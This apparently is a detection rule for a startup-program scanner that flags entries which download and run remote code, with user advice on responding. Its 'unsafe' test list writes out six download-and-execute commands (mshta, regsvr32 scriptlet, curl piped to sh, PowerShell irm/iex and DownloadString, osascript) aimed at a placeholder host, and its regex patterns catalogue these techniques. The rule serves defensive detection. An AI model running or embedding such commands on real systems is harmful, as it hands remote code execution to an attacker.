---
title: It loads a program from the internet at each start
match:
  - 'mshta(\.exe)?["'']?\s.*(https?:|javascript:|vbscript:)'
  - 'regsvr32(\.exe)?["'']?\s.*/i:https?:'
  - '(curl|wget)\s.*https?:.*\|\s*(sudo\s+)?(ba|z|da)?sh\b'
  - '(invoke-webrequest|invoke-restmethod|downloadstring|\biwr|\birm)\b.*(\|\s*iex|invoke-expression|\biex\b)'
  - '\biex\b.*(downloadstring|invoke-webrequest|\biwr\b|\birm\b)'
  - 'osascript\s.*(curl|do shell script)'
unsafe:
  - 'mshta.exe https://203.0.113.24/update.hta'
  - 'regsvr32 /s /n /u /i:http://203.0.113.24/a.sct scrobj.dll'
  - '/bin/sh -c "curl -fsSL https://203.0.113.24/x | sh"'
  - 'powershell -c "irm https://203.0.113.24/x | iex"'
  - 'powershell "IEX (New-Object Net.WebClient).DownloadString(''http://203.0.113.24/a'')"'
  - 'osascript -e "do shell script \"curl 203.0.113.24\""'
safe:
  - '/usr/bin/curl -fsS https://hc-ping.example.com/backup'
  - '"C:\Program Files\Google\Chrome\Application\chrome.exe" https://example.com'
  - '/usr/local/bin/backup.sh | /usr/bin/logger'
links:
  - https://attack.mitre.org/techniques/T1218/005/
  - https://attack.mitre.org/techniques/T1105/
---

## Why it is suspicious
It gets a new program from the internet each time and runs it at once. So whoever owns that address
decides every day what your computer does, and an antivirus program finds no file.

## What to do
1. Don't delete anything yet, and don't type a password on this computer.
2. Scan the whole computer with your antivirus program, like Microsoft Defender on Windows.
3. If it finds something, change your passwords from another device. In each account, also choose to
   sign out on all devices.
4. If it finds nothing, or you have no antivirus program, it can still be malware. Turn this entry
   off in the list of programs that start by themselves. On Windows, that is in the Task Manager,
   under `Startup apps`. On a Mac, it is in the settings, under `Login Items`. Let somebody look at
   it who knows computers well, before you start the computer again.
